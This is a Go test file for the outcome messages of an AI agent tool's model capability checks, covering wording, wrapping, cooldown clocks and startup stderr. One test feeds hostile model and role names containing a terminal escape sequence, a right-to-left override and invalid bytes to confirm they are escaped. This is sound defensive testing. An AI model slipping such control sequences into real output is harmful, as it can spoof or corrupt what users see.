		{kind: lookupRefused, operation: "model list (GET /v1/models)", endpoint: "http://127.0.0.1:1"},
		{kind: lookupHostNotFound, operation: "model list (GET /v1/models)"},
		{kind: lookupCertificate, operation: "tool check"},
		{kind: lookupTimeout, operation: "model detail"},
		{kind: lookupProxy, operation: "model list (GET /v1/models)", endpoint: "http://127.0.0.1:1"},
	}
	for cause := outcomePassed; cause <= outcomeNoCandidate; cause++ {
		for _, d := range details {
			for _, pos := range []int{-1, 0, 1} {
				key := keyPM
				if pos < 0 { // a recommendation-level outcome has no provider
					key = provider.ModelKey{}
				}
				o := chainOutcome{chain: chainAgent, selector: "p/m", key: key, position: pos, chainLen: 2,
					roles: []string{"SOMEROLE"}, cause: cause, lookup: d}
				var e attentionEntry
				func() {
					defer func() {
						if r := recover(); r != nil {
							t.Fatalf("cause %d, lookup %+v, position %d: panic %v", cause, d, pos, r)
						}
					}()
					e = outcomeEntry([]chainOutcome{o}, callerFatal, repairFacts{})
				}()
				got := entryTextOf(e)
				for _, bad := range []string{"SOMEROLE", "fix -", "-probe-all", "api key ("} {
					if strings.Contains(got.headline+got.fix, bad) {
						t.Errorf("cause %d, lookup %+v, position %d: %q names %q", cause, d, pos, got.fix, bad)
					}
				}
				// No empty slot: a missing path, key, flag or defaults key
				// leaves no hole in the sentence.
				text := got.headline + "\n" + got.fix
				for _, hole := range []string{"in ,", "in )", "in ;", "in \n", "  ", "set  in", "''s", " 's", "( ", " )"} {
					if strings.Contains(text, hole) || strings.HasSuffix(got.fix, " in") {
						t.Errorf("cause %d, lookup %+v, position %d: %q has an empty slot (%q)", cause, d, pos, text, hole)
					}
				}
			}
		}
	}
	if groups := groupOutcomes([]chainOutcome{{cause: outcomeNotListed, roles: []string{"r"}}}, repairFacts{}, false); len(groups) != 1 {
		t.Errorf("groups = %+v", groups)
	}
}

// TestHTTPStatusNeverSplits: "HTTP <status>" stays on one line at every width.
func TestHTTPStatusNeverSplits(t *testing.T) {
	k, _ := parseSelector("prov/model")
	base := chainOutcome{chain: chainAgent, selector: "prov/model", key: k, chainLen: 1}
	mk := func(c outcomeCause, status int) chainOutcome {
		o := base
		o.cause = c
		o.lookup = lookupDetail{kind: lookupHTTP, operation: "tool check", status: status}
		return o
	}
	for _, o := range []chainOutcome{mk(outcomeCheckFailed, 401), mk(outcomeLookupFailed, 403), mk(outcomeLookupFailed, 500)} {
		e := outcomeEntry([]chainOutcome{o}, callerSwitchRefused, repairFacts{})
		for w := 10; w < 90; w++ {
			for _, l := range wrapParts(e.headline, w, "", "   ") {
				if strings.HasSuffix(l, "HTTP") {
					t.Errorf("width %d splits the status: %q", w, l)
				}
			}
		}
	}
}

// The startup callers (#857 PR 2b) say golem goes on without the entry, in
// the plural when the group names two or more models, and that a model whose
// check was not run may be refused at its first route; every earlier caller
// answers as it did.
func TestStartupConsequences(t *testing.T) {
	for _, tt := range []struct {
		caller  callerKind
		cause   outcomeCause
		members int
		want    string
	}{
		{callerStartup, outcomeNotListed, 1, "Golem works without it."},
		{callerStartup, outcomeNotListed, 2, "Golem works without them."},
		{callerStartup, outcomeLookupFailed, 3, "Golem works without them."},
		{callerStartup, outcomeNotChecked, 1, "Golem works; golem may refuse it when it first routes to it."},
		{callerStartupDispatch, outcomeNoToolCall, 1, "Dispatched children work without it."},
		{callerStartupDispatch, outcomeNotListed, 2, "Dispatched children work without them."},
		{callerStartupDispatch, outcomeNotChecked, 1, "Dispatched children work; golem may refuse it when it first routes to it."},
		{callerFatal, outcomeNotListed, 2, "Golem does not start."},
		{callerSwitchRefused, outcomeNotChecked, 1, "It may still work; golem keeps the current model."},
		{callerSwitchRefused, outcomeNotListed, 2, "Golem keeps the current model."},
		{callerSwitchWarned, outcomeNotListed, 2, "The chain passed its check; /model shows it."},
		{callerRecipeWarned, outcomeNotListed, 1, "The hinted chain passed its check for this goal."},
		{callerRecipeRefused, outcomeNotListed, 1, "The recipe's goal does not run; the current model stays."},
	} {
		if got := tt.caller.consequenceFor(tt.cause, tt.members); got != tt.want {
			t.Errorf("caller %d consequenceFor(%d, %d) = %q, want %q", tt.caller, tt.cause, tt.members, got, tt.want)
		}
	}
	// outcomeEntry counts the models a group names.
	two := []chainOutcome{
		{chain: chainAgent, selector: "p/a", key: provider.ModelKey{Provider: "p", Model: "a"}, position: 1, chainLen: 3, roles: []string{"fa"}, cause: outcomeNotListed},
		{chain: chainAgent, selector: "p/b", key: provider.ModelKey{Provider: "p", Model: "b"}, position: 2, chainLen: 3, roles: []string{"fb"}, cause: outcomeNotListed},
	}
	rf := copyFacts(t, true, false, false)
	if got := outcomeEntry(two, callerStartup, rf).consequence; got != "Golem works without them." {
		t.Errorf("two-model group consequence = %q", got)
	}
	if got := outcomeEntry(two[:1], callerStartup, rf).consequence; got != "Golem works without it." {
		t.Errorf("one-model group consequence = %q", got)
	}
}

// outcomeChainLine is one -v line: two spaces, the position padded to 11
// columns, the roles and selector (each cleaned, " · " only when a role names
// it), two spaces and the outcome's code.
func TestOutcomeChainLine(t *testing.T) {
	k := provider.ModelKey{Provider: "local", Model: "m"}
	for _, tt := range []struct {
		o    chainOutcome
		want string
	}{
		{chainOutcome{selector: "local/m", key: k, position: 0, roles: []string{"agent"}, cause: outcomePassed}, "  primary    agent · local/m  passed"},
		{chainOutcome{selector: "local/m", key: k, position: 2, roles: []string{"fb"}, cause: outcomeDeferred}, "  fallback 2 fb · local/m  deferred"},
		{chainOutcome{selector: "local/m", key: k, position: 1, cause: outcomeNotListed}, "  fallback 1 local/m  not listed"},
		{chainOutcome{selector: "m", key: provider.ModelKey{Model: "m"}, position: 1, cause: outcomeLookupFailed}, "  fallback 1 m  lookup failed"},
		{chainOutcome{chain: chainRecommend, key: k, position: -1, cause: outcomePassed}, "  recommended model on local  passed"},
		{chainOutcome{selector: "local/m", key: k, position: 1, roles: []string{"a", "b"}, cause: outcomeNoToolCall}, "  fallback 1 a, b · local/m  no tool call"},
	} {
		if got := outcomeChainLine(tt.o, time.Time{}); got != tt.want {
			t.Errorf("outcomeChainLine(%+v) =\n%q\nwant\n%q", tt.o, got, tt.want)
		}
	}
	// Every cause has a short code, and none is empty.
	for c := outcomePassed; c <= outcomeNoCandidate; c++ {
		line := outcomeChainLine(chainOutcome{selector: "local/m", key: k, position: 1, cause: c}, time.Time{})
		if code := strings.TrimPrefix(line, "  fallback 1 local/m  "); code == "" || code == line {
			t.Errorf("cause %d has no short code: %q", c, line)
		}
	}
	// Hostile role and model names stay on one escaped line.
	hostile := chainOutcome{selector: "p/m", key: provider.ModelKey{Provider: "p\u202e", Model: "m\n\xff"}, position: 0, roles: []string{"r\x1b[2J"}, cause: outcomePassed}
	if got := outcomeChainLine(hostile, time.Time{}); strings.ContainsAny(got, "\n\x1b\u202e") || !utf8.ValidString(got) || !strings.Contains(got, `r\x1b[2J · p\u202e/m\n`+"\ufffd") {
		t.Errorf("hostile line = %q", got)
	}
}

// evidenceResolver is a fakeToolResolver that also returns check evidence, as
// *provider.ModelRegistry does (toolCallEvidenceResolver).
type evidenceResolver struct {
	*fakeToolResolver
	checks map[provider.ModelKey]provider.ToolCallEvidence
}

func (f evidenceResolver) ResolveToolCallEvidence(ctx context.Context, key provider.ModelKey) (fingerprint.CapProbeState, provider.ToolCallEvidence, error) {
	state, err := f.ResolveToolCall(ctx, key)
	return state, f.checks[key], err
}

// An inconclusive check's evidence reaches its outcome on both call sites: a
// chain entry and a recommendation candidate.
func TestInconclusiveEvidenceReachesOutcomes(t *testing.T) {
	key := provider.ModelKey{Provider: "p", Model: "m"}
	check := provider.ToolCallEvidence{Detail: fingerprint.DetailCutOff, ExpiresAt: time.Date(2026, 12, 6, 10, 0, 0, 0, time.UTC), Known: true}
	resolver := func() evidenceResolver {
		return evidenceResolver{
			fakeToolResolver: &fakeToolResolver{states: map[provider.ModelKey]fingerprint.CapProbeState{key: fingerprint.CapProbeInconclusive}},
			checks:           map[provider.ModelKey]provider.ToolCallEvidence{key: check},
		}
	}
	reg := fakeReg{byKey: map[provider.ModelKey]provider.Capability{key: provider.CapChat | provider.CapStream}}
	_, chain, _ := preflightToolCapable(t.Context(), reg, chainRoute{chain: []string{"p/m"}, label: "agent"}, noEndpoints, resolver())
	if len(chain) != 1 || chain[0].cause != outcomeInconclusive || chain[0].check != check {
		t.Errorf("chain outcomes = %+v; want one inconclusive carrying %+v", chain, check)
	}
	rec := ocReg{calls: &[]string{}, rec: []provider.ModelKey{key}}
	_, recommended, _ := preflightToolCapable(t.Context(), rec, chainRoute{label: "agent"}, noEndpoints, resolver())
	if len(recommended) != 1 || recommended[0].cause != outcomeInconclusive || recommended[0].check != check {
		t.Errorf("recommendation outcomes = %+v; want one inconclusive carrying %+v", recommended, check)
	}
}

// inconclusiveAt is an inconclusive fallback outcome carrying check.
func inconclusiveAt(check provider.ToolCallEvidence) chainOutcome {
	return chainOutcome{selector: "local/m", key: provider.ModelKey{Provider: "local", Model: "m"}, position: 1, cause: outcomeInconclusive, check: check}
}

// Each stored reason has its words on the entry and the -v line; an unknown
// or empty reason, or one the provider did not mark known, keeps today's
// sentence and the bare code.
func TestInconclusiveReasonWords(t *testing.T) {
	now := time.Date(2026, 12, 5, 10, 0, 0, 0, time.Local)
	for _, tt := range []struct {
		detail string
		known  bool
		words  string
	}{
		{fingerprint.DetailToolIgnored, true, "the model did not call the test tool"},
		{fingerprint.DetailToolNotCalled, true, "the model did not call the test tool on the retried request"},
		{fingerprint.DetailRequestRejected, true, "the server rejected both test requests"},
		{fingerprint.DetailCutOff, true, "the reply hit its length limit before a complete call"},
		{fingerprint.DetailToolCallInvalid, true, "the model's call did not match the check's rules"},
		{fingerprint.DetailCheckFailed, true, "the check request failed before it settled anything"},
		{"", false, ""},
		{"other", false, ""},
		{fingerprint.DetailRunRefused, false, ""},
		{fingerprint.DetailCutOff, false, ""},
		{"new_reason", true, ""},
	} {
		o := inconclusiveAt(provider.ToolCallEvidence{Detail: tt.detail, Known: tt.known})
		reason, code := "The tool-call check was inconclusive.", "inconclusive"
		if tt.words != "" {
			reason, code = "The tool-call check was inconclusive: "+tt.words+".", "inconclusive: "+tt.words
		}
		if got := partsText(outcomeEntry([]chainOutcome{o}, callerStartup, repairFacts{now: now}).reason); got != reason {
			t.Errorf("%q known %v: reason = %q; want %q", tt.detail, tt.known, got, reason)
		}
		if got, want := outcomeChainLine(o, now), "  fallback 1 local/m  "+code; got != want {
			t.Errorf("%q known %v: -v line = %q; want %q", tt.detail, tt.known, got, want)
		}
	}
}

// The cooldown sentence names the expiry in the display clock's zone, the date
// only when it is not today's there, and only while the cooldown holds at the
// display clock. The clock is in a fixed zone 5 hours behind UTC and the
// expiries are in UTC, so the zone conversion is tested on any runner.
func TestInconclusiveCooldownClock(t *testing.T) {
	zone := time.FixedZone("UTC-5", -5*60*60)
	morning := time.Date(2026, 12, 5, 10, 0, 0, 0, zone)
	evening := time.Date(2026, 12, 5, 20, 0, 0, 0, zone) // already Dec 6 in UTC
	lateNight := time.Date(2026, 12, 5, 23, 30, 0, 0, zone)
	for _, tt := range []struct {
		name    string
		now     time.Time
		expires time.Time
		at      string // "" for no sentence
	}{
		{"same day", morning, morning.Add(5 * time.Minute).UTC(), "10:05"},
		{"same day here, the next day in UTC", evening, evening.Add(time.Hour).UTC(), "21:00"},
		{"another day, one hour away", lateNight, lateNight.Add(time.Hour).UTC(), "Dec 6 00:30"},
		{"another day, 24 hours away", morning, morning.Add(24 * time.Hour).UTC(), "Dec 6 10:00"},
		{"expired", morning, morning.Add(-time.Minute).UTC(), ""},
		{"at the expiry", morning, morning.UTC(), ""},
		{"no expiry", morning, time.Time{}, ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			if got := cooldownAt(tt.expires, tt.now); got != tt.at {
				t.Errorf("cooldownAt = %q; want %q", got, tt.at)
			}
			known := inconclusiveAt(provider.ToolCallEvidence{Detail: fingerprint.DetailRequestRejected, ExpiresAt: tt.expires, Known: true})
			native := inconclusiveAt(provider.ToolCallEvidence{ExpiresAt: tt.expires})
			reason := "The tool-call check was inconclusive: the server rejected both test requests."
			line, nativeLine := "  fallback 1 local/m  inconclusive: the server rejected both test requests", "  fallback 1 local/m  inconclusive"
			if tt.at != "" {
				reason += " Its cooldown expires at " + tt.at + "."
				line += "; cooldown expires at " + tt.at
				nativeLine += "; cooldown expires at " + tt.at
			}
			if got := partsText(outcomeEntry([]chainOutcome{known}, callerStartup, repairFacts{now: tt.now}).reason); got != reason {
				t.Errorf("reason = %q; want %q", got, reason)
			}
			if got := outcomeChainLine(known, tt.now); got != line {
				t.Errorf("-v line = %q; want %q", got, line)
			}
			if got := outcomeChainLine(native, tt.now); got != nativeLine {
				t.Errorf("native -v line = %q; want %q", got, nativeLine)
			}
		})
	}
	// A zero display clock is the time of drawing for the entry and the -v
	// line alike: a cooldown that ended an hour ago shows on neither, one
	// that ends in an hour on both.
	for _, tt := range []struct {
		expires time.Time
		shows   bool
	}{{time.Now().Add(-time.Hour), false}, {time.Now().Add(time.Hour), true}} {
		o := inconclusiveAt(provider.ToolCallEvidence{Detail: fingerprint.DetailRequestRejected, ExpiresAt: tt.expires, Known: true})
		entry := partsText(outcomeEntry([]chainOutcome{o}, callerStartup, repairFacts{}).reason)
		if strings.Contains(entry, "cooldown") != tt.shows || strings.Contains(outcomeChainLine(o, time.Time{}), "cooldown") != tt.shows {
			t.Errorf("zero clock, expiry %s: entry %q, -v line %q; want a cooldown shown %v on both", tt.expires, entry, outcomeChainLine(o, time.Time{}), tt.shows)
		}
	}
	// The time is one field: at no width does the wrap split it, though a
	// plain run of the same words breaks inside it (at width 14, for one).
	known := inconclusiveAt(provider.ToolCallEvidence{Detail: fingerprint.DetailRequestRejected, ExpiresAt: lateNight.Add(time.Hour), Known: true})
	reason := outcomeEntry([]chainOutcome{known}, callerStartup, repairFacts{now: lateNight}).reason
	for width := 12; width <= 120; width++ {
		if got := strings.Join(wrapParts(reason, width, "", ""), "\n"); !strings.Contains(got, "Dec 6 00:30") {
			t.Fatalf("width %d split the cooldown time:\n%s", width, got)
		}
	}
}

// TestRecommendationNamesSelector pins that a recommendation outcome's human
// renderers name the configured provider, never the model name the server's
// listing chose, and never a count (#917 §7.2): the entry headline and repair,
// the -v chain line, and main's fatal block.
func TestRecommendationNamesSelector(t *testing.T) {
	first := hostileText + "a"
	count := regexp.MustCompile(`\d+ models?\b`)
	rf := copyFacts(t, true, false, false)
	rec := func(cause outcomeCause, l lookupDetail) chainOutcome {
		return chainOutcome{chain: chainRecommend, key: provider.ModelKey{Provider: "p", Model: first}, position: -1, cause: cause, lookup: l}
	}
	http400 := lookupDetail{kind: lookupHTTP, status: http.StatusBadRequest}
	const declare = `if you know it calls tools, declare "chat", "stream" and "tool_call" for p's recommended model in ~/proj/models.json, then restart golem (see docs/golem.md, Capability checks)`
	for _, tt := range []struct {
		name                    string
		o                       chainOutcome
		line                    string
		headline, reason, fixed string // the entry, whole
	}{
		{"inconclusive", rec(outcomeInconclusive, lookupDetail{}), "  recommended model on p  inconclusive",
			"p's recommended model is not confirmed to call tools", "The tool-call check was inconclusive.", declare},
		{"not checked", rec(outcomeNotChecked, lookupDetail{}), "  recommended model on p  not checked",
			"p's recommended model was not checked", "This run's automatic checks are used up.", declare},
		{"not declared", rec(outcomeNotDeclared, lookupDetail{}), "  recommended model on p  not declared",
			"p's recommended model is not declared with chat, stream and tool_call", "", declare},
		{"no tool call", rec(outcomeNoToolCall, lookupDetail{}), "  recommended model on p  no tool call",
			"p's recommended model is recorded as not calling tools", "", declare},
		{"check failed", rec(outcomeCheckFailed, lookupDetail{}), "  recommended model on p  check failed",
			"p's recommended model's tool-call check failed", "", "run golem again; if it keeps failing and you know it calls tools, declare \"chat\", \"stream\" and \"tool_call\" for p's recommended model in ~/proj/models.json, then restart golem (see docs/golem.md, Capability checks)"},
		{"check failed http", rec(outcomeCheckFailed, http400), "  recommended model on p  check failed",
			"p's recommended model's tool-call check failed (HTTP 400)", "", "check that p accepts tool-call requests for p's recommended model"},
		{"check refused", rec(outcomeCheckFailed, lookupDetail{kind: lookupHTTP, status: http.StatusUnauthorized}), "  recommended model on p  check failed",
			"p refused the tool check for p's recommended model (HTTP 401)", "", "check its api key in ~/proj/models.json"},
		{"passed", rec(outcomePassed, lookupDetail{}), "  recommended model on p  passed", "", "", ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			if got := outcomeChainLine(tt.o, time.Time{}); got != tt.line {
				t.Errorf("chain line = %q, want %q", got, tt.line)
			}
			if tt.o.cause == outcomePassed {
				return
			}
			e := entryTextOf(outcomeEntry([]chainOutcome{tt.o}, callerFatal, rf))
			all := e.headline + "\n" + e.reason + "\n" + e.fix
			assertNoHostile(t, all)
			if e.headline != tt.headline || e.reason != tt.reason || e.fix != tt.fixed || count.MatchString(all) {
				t.Errorf("entry =\n%s\nwant\n%s\n%s\n%s", all, tt.headline, tt.reason, tt.fixed)
			}
		})
	}
	// A provider-less recommendation outcome keeps its wording.
	if got := outcomeChainLine(chainOutcome{chain: chainRecommend, position: -1, cause: outcomeNoCandidate}, time.Time{}); got != "  recommended   no candidate" {
		t.Errorf("provider-less chain line = %q", got)
	}

	// The real path: run 1 checks the first candidate (inconclusive), which
	// spends the run's allowance, so the second is not checked and main prints
	// its fatal block. Run 2 leaves the first on its cooldown and checks the
	// second, which passes.
	// The candidates' names come only from the server's listing (a catalog
	// family without tools, so each needs a check): config names another
	// model, which no role reaches.
	first, second := "deepseek-r1:"+hostileText+"-a", "deepseek-r1:"+hostileText+"-b"
	srv := newMCServer(t)
	srv.ids = []string{first, second}
	srv.reply = rejectChecks(first)
	cfg := strings.Replace(mcConfig(srv.URL, "openai-compat", "configured"), `"defaults": {"agent": "r0"}`, `"defaults": {}`, 1)
	e := newMCEnv(t, cfg)
	exit, _, stderr := runMainEnv(t, []string{"XDG_DATA_HOME=" + os.Getenv("XDG_DATA_HOME")}, "-config", e.cfg, "-root", e.root, "-no-probe", "-no-session", "-no-memory", "-no-rag",
		"-no-project-context", "-no-git-context", "-no-auto-index", "-v", "-p", "say done")
	if exit == 0 {
		t.Fatalf("run 1 exit 0, want the unconfirmed recommendation to stop it:\n%s", stderr)
	}
	// The complete stderr, progress lines and fatal block included, whole: a
	// candidate's name came from the server's listing (#917 B3). Only the
	// cooldown's clock time varies.
	assertNoHostile(t, stderr)
	fix := `if you know it calls tools, declare "chat", "stream" and "tool_call" for lc's recommended model in ` + e.cfg +
		`, then run again (see docs/golem.md, Capability checks)`
	want := "── model servers ── where this session's model requests can go ─────────────────\n" +
		"On this machine (allowed automatically)\n" +
		"  lc  " + srv.URL + "\n" +
		"      used for  chat\n" +
		"      checks    capabilities, model list\n" +
		`capability check: a model on "lc" at "` + strings.TrimPrefix(srv.URL, "http://") + `" via chat-stream-tools: reserving 2 requests, each requesting up to 2048 output tokens` + "\n" +
		`capability check: a model on "lc" finished: 2 requests sent` + "\n" +
		`capability check: a model on "lc" not checked: this run's automatic checks are used up` + "\n\n" +
		"golem: no recommended model could be confirmed to call tools\n" +
		"   1  lc's recommended model is not confirmed to call tools\n" +
		"      The tool-call check was inconclusive: the server rejected both test requests. Its cooldown expires at TIME.\n" +
		"      Golem does not start.\n" +
		"      Fix: " + fix + "\n" +
		"   2  lc's recommended model was not checked\n" +
		"      This run's automatic checks are used up.\n" +
		"      Golem does not start.\n" +
		"      Fix: " + fix + "\n"
	if got := regexp.MustCompile(`expires at [A-Z][a-z]{2} \d{1,2} \d{2}:\d{2}\.`).ReplaceAllString(stderr, "expires at TIME."); got != want {
		t.Errorf("run 1 stderr =\n%s\nwant\n%s", got, want)
	}
	stderr, err := autoRun(t, e, []string{"-v"}, func(*replSession) error { return nil })
	if err != nil {
		t.Fatalf("run 2 = %v\n%s", err, stderr)
	}
	if srv.checksOf(second) == 0 {
		t.Fatalf("the second candidate was never checked:\n%s", stderr)
	}
	assertNoHostile(t, stderr)
	// The complete stderr, whole. Only the workspace row's layout (its
	// path's length decides whether it wraps) and the cooldown's clock time
	// vary.
	root, err := filepath.EvalSymlinks(e.root)
	if err != nil {
		t.Fatal(err)
	}
	want = "── model servers ── where this session's model requests can go ─────────────────\n" +
		"On this machine (allowed automatically)\n" +
		"  lc  " + srv.URL + "\n" +
		"      used for  chat, summaries\n" +
		"      checks    capabilities, model list\n" +
		`capability check: a model on "lc" at "` + strings.TrimPrefix(srv.URL, "http://") + `" via chat-stream-tools: reserving 2 requests, each requesting up to 2048 output tokens` + "\n" +
		`capability check: a model on "lc" finished: 1 request sent` + "\n\n" +
		"── golem ───────────────────────────────────────────────────────────────────────\n" +
		"workspace ROOT (persistence off)\n" +
		"primary    model recommendation (use case: agent)\n" +
		"commands   none (inspect profile)\n" +
		"profile    inspect (default)\n" +
		"mode       plan\n\n" +
		"── details ─────────────────────────────────────────────────────────────────────\n" +
		"guards: invariants, egress, child_scope_denials (always on; -interceptors adds detectors, secrets, configured secrets, canary)\n" +
		"no defaults.agent configured; using model recommendation (run will route to the recommended model)\n" +
		"input ceiling: 63488 tokens (chain minimum)\n" +
		"permissions: profile=inspect tools=read_file,search,glob,list commands=n/a scratch=off verification=none; restart with -runtime-profile trusted to enable retrieval, memory tools, writes or commands\n" +
		"tool-capability check at startup\n" +
		"  recommended model on lc  inconclusive: the server rejected both test requests; cooldown expires at TIME\n" +
		"  recommended model on lc  passed\n\n" +
		"/status shows destinations, guards, permissions and the model chain\n\n"
	got := regexp.MustCompile(`expires at [A-Z][a-z]{2} \d{1,2} \d{2}:\d{2}`).ReplaceAllString(stderr, "expires at TIME")
	// The row's own spacing: two spaces after the label, or the label alone
	// and the path on the next line at the indent wrapParts gives a token
	// that wide; then a space, or the state on its own line at the 11-column
	// indent. A blank line or other spacing is left in and fails.
	indent := strings.Repeat(" ", min(11, max(0, 80-len(root))))
	row := regexp.MustCompile(`(?m)^workspace(?:  |\n` + indent + `)` + regexp.QuoteMeta(root) + `(?: |\n {11})\(persistence off\)$`)
	got = row.ReplaceAllString(got, "workspace ROOT (persistence off)")
	if got != want {
		t.Errorf("run 2 stderr =\n%s\nwant\n%s", got, want)
	}
}

// allConfigured is a progress printer's configured predicate for a test whose
// keys all come from config.
func allConfigured(provider.ModelKey) bool { return true }

func TestFailedPreflightCapsSelectorDisplayOnly(t *testing.T) {
	longID := strings.Repeat("m", 160)
	key := provider.ModelKey{Provider: "p", Model: longID}
	other := provider.ModelKey{Provider: "p", Model: "other"}
	raw := key.String()
	route := chainRoute{chain: []string{raw, other.String()}, label: "agent"}
	for _, tc := range []struct {
		name       string
		cause      error
		wantSingle string
		wantRepair string
	}{
		{"not listed", provider.ErrModelNotFound, longID[:99] + "…", "pick a model name p lists"},
		{"lookup failed", connStatusErr{code: 503}, raw[:99] + "…", "check that p is running"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var calls []string
			reg := ocReg{calls: &calls, errs: map[provider.ModelKey]error{key: tc.cause, other: tc.cause}}
			_, outcomes, err := preflightToolCapable(t.Context(), reg, route, endpoint, nil)
			if err == nil || len(outcomes) != 2 || !strings.Contains(err.Error(), raw) {
				t.Fatalf("preflight returned %d outcomes and machine error %v, want both models and full selector", len(outcomes), err)
			}
			entry := entryTextOf(outcomeEntry(outcomes, callerSwitchRefused, repairFacts{}))
			wantNames := "2 models: \"" + longID[:99] + "…\", other"
			if !strings.Contains(entry.headline, wantNames) || !strings.Contains(entry.fix, tc.wantRepair) {
				t.Errorf("grouped failure = %+v, want %q and %q", entry, wantNames, tc.wantRepair)
			}
			line := outcomeChainLine(outcomes[0], time.Time{})
			if !strings.Contains(line, raw[:99]+"…  ") || strings.Contains(line, raw) {
				t.Errorf("verbose failure line = %q, want capped selector followed by result", line)
			}
			single := entryTextOf(outcomeEntry(outcomes[:1], callerSwitchRefused, repairFacts{}))
			if !strings.Contains(single.headline, `"`+tc.wantSingle+`"`) {
				t.Errorf("single failure = %q, want selector %q", single.headline, tc.wantSingle)
			}
		})
	}
}

func TestProbeBudgetRefusalCapsModel(t *testing.T) {
	var out strings.Builder
	model := provider.ModelKey{Provider: "p", Model: strings.Repeat("m", 160)}
	printProgress := probeProgressPrinter(&out, func(key provider.ModelKey) bool { return key == model })
	printProgress(provider.CapabilityProbeProgress{Key: model, Stage: "started"})
	if !strings.Contains(out.String(), model.String()) {
		t.Fatalf("started line lost the model name: %q", out.String())
	}
	out.Reset()
	printProgress(provider.CapabilityProbeProgress{Key: model, Stage: "budget_exhausted"})
	if want := "capability check: \"" + model.String()[:99] + "…\" not checked: " + automaticChecksUsedUpProgress + "\n"; out.String() != want {
		t.Errorf("refusal = %q, want %q", out.String(), want)
	}
}
